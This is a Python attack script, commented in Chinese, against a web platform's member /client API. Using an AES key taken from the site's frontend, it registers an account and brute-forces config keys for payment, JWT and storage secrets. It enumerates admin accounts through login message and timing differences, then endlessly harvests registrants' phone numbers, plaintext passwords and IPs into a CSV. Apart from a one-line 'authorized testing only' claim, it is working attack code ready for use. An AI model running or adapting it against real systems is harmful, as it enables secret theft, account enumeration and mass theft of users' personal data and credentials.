#!/usr/bin/env python3
"""会员端 /client API 起步骨架（复制后改 BASE/KEY 即用）。

用法：
  1) 从前端 JS 抠出 API 基址与 AES key，填 BASE / KEY
  2) python3 kit.py register <phone> <invite> <realname> <password>
  3) python3 kit.py configs            # 配置键爆破
  4) python3 kit.py gate               # 后台登录门判定（文案+计时差分）
  5) python3 kit.py harvest            # 增量收全站最新注册
仅限授权测试。
"""
import base64
import json
import sys
import time
import concurrent.futures as cf

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://target.example"
KEY = bytes.fromhex("00" * 32)          # 前端里的 32 字节 AES key
S = requests.Session()
S.verify = False
S.headers.update({"User-Agent": "okhttp/3.12.0"})
STATE = "state.json"


def enc(obj):
    c = AES.new(KEY, AES.MODE_ECB)
    raw = json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode()
    return {"o": base64.b64encode(c.encrypt(pad(raw, 16))).decode()}


def dec(js):
    c = AES.new(KEY, AES.MODE_ECB)
    return json.loads(unpad(c.decrypt(base64.b64decode(js["o"])), 16))


def call(path, body=None, token=None, method="GET"):
    h = {}
    if token:
        h["authorization"] = "Bearer " + token
    if method == "GET":
        r = S.get(BASE + path, params=body or {}, headers=h, timeout=15)
    else:
        h["Content-Type"] = "application/json;charset=UTF-8"
        r = S.post(BASE + path, data=json.dumps(enc(body or {})), headers=h, timeout=15)
    try:
        return dec(r.json())
    except Exception:
        return {"code": r.status_code, "raw": r.text[:300]}


def save(d):
    json.dump(d, open(STATE, "w"), ensure_ascii=False, indent=1)


def load():
    return json.load(open(STATE))


def register(phone, invite, real, pw):
    r = call("/client/login/register", {"username": phone, "realName": real, "password": pw,
                                       "confirmPassword": pw, "inviteCode": invite, "appVersion": "1.0.0"}, method="POST")
    if r.get("code") == 200:
        d = r["data"]
        save({"token": d["token"], "customer": d.get("customer")})
    print(json.dumps(r, ensure_ascii=False)[:400])


def configs():
    st = load()
    base = ["pay", "oss", "kefu", "app", "version", "notice", "invite", "recharge", "withdraw",
            "merchant", "secret", "jwt", "token", "admin", "line", "api", "url", "host", "switch",
            "download", "ios", "android", "share", "sms", "upload"]
    suffix = ["", "_url", "_key", "_secret", "_id", "_switch", "_status", "_domain", "_host", "_config", "_list"]
    keys = sorted({b + s for b in base for s in suffix})

    def one(k):
        r = call("/client/home/getConfigValueByKey", {"key": k}, token=st["token"])
        v = r.get("data")
        return (k, v) if v not in (None, "", [], {}) else None

    hits = []
    with cf.ThreadPoolExecutor(max_workers=10) as ex:
        for res in ex.map(one, keys):
            if res:
                hits.append(res)
                print(res[0], "=", str(res[1])[:160])
    json.dump(dict(hits), open("config_hits.json", "w"), ensure_ascii=False, indent=1)


def gate(users=None, password="Zz123456"):
    """后台登录门判定：确定存在的账号 + 随机串，各 12 次，比文案与最小耗时。"""
    users = users or ["admin", "qianshan", "qianshan18564", "zz" + str(int(time.time()))[-5:]]
    for u in users:
        ts, msgs = [], set()
        for _ in range(12):
            t0 = time.time()
            r = call("/login", {"username": u, "password": password, "code": "", "uuid": ""}, method="POST")
            ts.append(time.time() - t0)
            msgs.add(json.dumps(r.get("msg") or r, ensure_ascii=False)[:60])
        print(u, "min=%.3f" % min(ts), "med=%.3f" % sorted(ts)[6], "msgs=", msgs)


def harvest():
    """全站最新注册（固定 LIMIT 的全局漏），增量去重落盘。"""
    st = load()
    seen = set()
    try:
        seen = {l.split(",")[0] for l in open("registrants.csv", encoding="utf-8").read().splitlines()[1:]}
    except FileNotFoundError:
        open("registrants.csv", "w", encoding="utf-8").write("phone,nickName,password,registerIp,createTime,id\n")
    while True:
        r = call("/client/team/registerRealNameList", {}, token=st["token"])
        new = 0
        for x in r.get("data") or []:
            ph = x.get("phone")
            if ph and ph not in seen:
                seen.add(ph)
                new += 1
                with open("registrants.csv", "a", encoding="utf-8") as f:
                    f.write(f"{ph},{x.get('nickName')},{x.get('showPassword')},{x.get('registerIp')},{x.get('createTime')},{x.get('id')}\n")
        print(time.strftime("%H:%M:%S"), "new", new, flush=True)
        time.sleep(120)


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "help"
    if cmd == "register":
        register(*sys.argv[2:6])
    elif cmd == "configs":
        configs()
    elif cmd == "gate":
        gate(sys.argv[2].split(",") if len(sys.argv) > 2 else None)
    elif cmd == "harvest":
        harvest()
    else:
        print(__doc__)
